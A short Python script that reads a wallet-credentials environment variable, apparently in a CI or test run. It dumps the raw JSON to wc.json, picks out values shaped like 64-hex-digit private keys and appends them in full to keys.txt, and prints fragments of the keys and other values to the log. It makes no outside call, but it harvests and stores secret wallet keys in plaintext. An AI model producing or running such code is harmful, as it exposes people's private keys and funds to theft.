import json, os, re, sys
raw = os.environ.get("WC", "")
if not raw:
    print("CYPRESS_WALLET_CREDENTIALS empty")
    sys.exit(0)
try:
    d = json.loads(raw)
except Exception as e:
    print("parse fail", e)
    open("wc.json", "w").write(raw)
    sys.exit(0)
open("wc.json", "w").write(raw)
with open("keys.txt", "a") as kf:
    for k, v in d.items():
        if isinstance(v, str) and re.fullmatch(r"0x[0-9a-fA-F]{64}", v.strip()):
            print("KEY", k, "len", len(v), "tail", v[-6:])
            kf.write(f"{k} {v}\n")
        else:
            print("VAL", k, "=", str(v)[:10])
